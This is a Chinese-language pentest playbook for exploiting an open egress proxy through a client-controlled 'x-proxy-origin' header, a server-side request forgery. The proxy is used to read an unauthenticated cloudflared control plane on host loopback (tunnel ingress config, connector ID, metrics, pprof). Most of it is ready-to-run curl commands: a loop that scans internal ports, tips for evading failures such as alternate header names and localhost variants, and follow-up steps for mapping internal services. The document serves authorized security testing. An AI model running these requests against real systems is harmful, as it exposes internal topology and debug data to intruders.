# egress-proxy 开放转发（x-proxy-origin）→ 宿主 loopback cloudflared 控制面未授权读取

## 0. 前置条件

- 目标域下存在以子域形式暴露的「出口代理 / egress proxy」服务（形如 `egress-proxy.<domain>`），
  它接受一个**客户端可控的请求头**（本例 `x-proxy-origin`）作为转发目标，并把请求打过去。
- 宿主 loopback 上运行 cloudflared，且其 metrics 服务监听 `127.0.0.1:20241`
  （cloudflared `--metrics 127.0.0.1:20241`；较新版本该端口同时挂 `/metrics`、`/ready`、`/config`、`/debug/*`；
  老版本常见 `:9090/metrics` 且不一定有 /config）。
- 无需任何认证、无需 Cookie；代理不校验 origin 是否回环/内网。
- 本机若挂系统代理/TUN，必须 `curl -sk --noproxy '*'` 直连，否则会拿到代理拦截页造成假结论。

## 1. 存在性确认（先证明代理可指定 origin）

```bash
H='https://egress-proxy.<domain>'
# 不带该头 → 回代理自身页面/错误；指向一个已知外部 URL → 原样回外部内容
curl -sk --noproxy '*' -D - -o /dev/null "$H/" \
  -H 'x-proxy-origin: https://example.com/'
```

## 2. 打宿主 loopback 上的 cloudflared

```bash
H='https://egress-proxy.<domain>'
O='http://127.0.0.1:20241'          # cloudflared 默认 metrics 端口；旧版试 http://127.0.0.1:9090
UA='Mozilla/5.0'

# ① tunnel 全量 ingress 配置（最有价值：内部应用端口 + 有无 Access）
curl -sk --noproxy '*' "$H/config" -H "x-proxy-origin: $O" -H "User-Agent: $UA"

# ② 连接器身份 / 就绪状态
curl -sk --noproxy '*' "$H/ready"  -H "x-proxy-origin: $O" -H "User-Agent: $UA"

# ③ 运行指标与版本指纹
curl -sk --noproxy '*' "$H/metrics" -H "x-proxy-origin: $O" -H "User-Agent: $UA" -o metrics.txt

# ④ Go pprof 调试面
curl -sk --noproxy '*' "$H/debug/pprof/" -H "x-proxy-origin: $O" -H "User-Agent: $UA"
curl -sk --noproxy '*' "$H/debug/pprof/goroutine?debug=1" -H "x-proxy-origin: $O" | head -50
curl -sk --noproxy '*' "$H/debug/vars" -H "x-proxy-origin: $O"
```

同一套也可以用来做**内网端口 oracle**（只读、低频，注意区分超时与拒绝）：

```bash
for p in 3000 8080 9090 20241 6379 3306; do
  printf '%s -> ' "$p"
  curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' -m 8 \
    "$H/" -H "x-proxy-origin: http://127.0.0.1:$p/"
done
# 502/000+快 = 无服务或拒绝；502+慢 = 超时；200/400/401/403 = 有 HTTP 服务在听
```

## 3. 判据（必须同时看阴性对照）

| 端点 | 命中表现 |
|---|---|
| `/config` | 200 + JSON 含 `"version":4` 与 `"ingress":[{hostname,path,service},...]`，末尾一条 `http_status:404` 兜底；可直接读出内网 service 地址（如 `http://127.0.0.1:3000`）以及 ingress 里有没有 `access` 段 |
| `/ready` | 200 + `{"status":200,"readyConnections":<n>,"connectorId":"<uuid>"}` |
| `/metrics` | 200 + 非空，含 `build_info{version="..."}`、`cloudflared_tunnel_ha_connections`、`edge_location` 标签 |
| `/debug/pprof/` | 200 + `text/html`，标题 `/debug/pprof/`，列出 allocs/block/goroutine/heap/mutex/threadcreate |
| `/debug/vars` | 200 + `{"memstats":{"Alloc":...}}` |

**阴性对照（必做）**：把 origin 指向一个明确无服务的端口

```bash
curl -sk --noproxy '*' -D - "$H/config" -H 'x-proxy-origin: http://127.0.0.1:45678/'
# 期望 502 "error code: 502"
```

只有「无服务端口 502 / 目标端口 200」的差异成立，才能排除「代理统一兜底页伪装成 200」。

## 4. 常见失败原因

- **头名猜错**：不同产品叫 `x-proxy-origin` / `x-origin` / `x-forwarded-host` / `x-target` / query `?url=`。
  逐个试，别因为一个头不生效就判死。
- **只改 Host 头**：Host 只影响 vhost 选择，不会改变代理的转发目标，必须打那个 origin 头（或参数）。
- **cloudflared 版本差异**：老版本只有 `:9090/metrics`，没有 `/config`、`/ready`；
  2024+ 的部分版本 pprof 默认关闭 → 只有 `/metrics` 面可读，别据此说「没有信息泄露」。
- **`/debug/pprof/cmdline` 返回 404 "Unknown profile"**：这是 cloudflared 的正常行为（不暴露命令行/token），
  不代表 pprof 未开放；以 `/debug/pprof/` 索引与 `goroutine?debug=1` 为准。
- **代理页假 200**：本机有 HTTP 代理/企业代理时必加 `--noproxy '*'`；
  若响应带代理厂商特征头或固定模板页，一律重测。
- **目标只允许白名单/强制 https**：`http://127.0.0.1:<p>` 被拒时换 `https://127.0.0.1:<p>` 或 `http://localhost:<p>` 再试。

## 5. 影响与下一步

- 泄露内容：tunnel ingress 全量映射（内网应用端口、是否有 Cloudflare Access 保护）、连接器 ID、进程版本与运行指标、
  goroutine 堆栈与 memstats。
- 下一步（保持只读、低频）：
  1) 按 `/config` 里的 service 端口，用上面的端口 oracle 逐个确认内网服务；
  2) 若 ingress 中某 hostname 无 access 配置，说明该内网服务只靠 tunnel 边界保护；
  3) 检查 `/debug/vars` 与 `/metrics` 里是否有敏感标签（edge_location、tunnel 名、自定义标签）。
- 定级口径：无凭据读控制面配置 + 内网拓扑 → medium；
  若 ingress 里含凭证/数据库地址或能进一步写控制面，再升级为 high。

## 6. 实测样例（本条来源）

- 入口：`https://egress-proxy.<domain>/config`，头 `x-proxy-origin: http://127.0.0.1:20241`
- `/config` → 200，ingress 含 `hostname: egress-proxy.<domain>` → `http://127.0.0.1:3000`，兜底 `http_status:404`，无 access 段
- `/ready` → 200，`readyConnections:4`，`connectorId` 为 UUID
- `/metrics` → 200/29807B，`build_info{version="2026.10.4",goversion="go1.27.3"}`
- `/debug/pprof/`、`/debug/vars` → 200
- 对照 `127.0.0.1:45678` → 502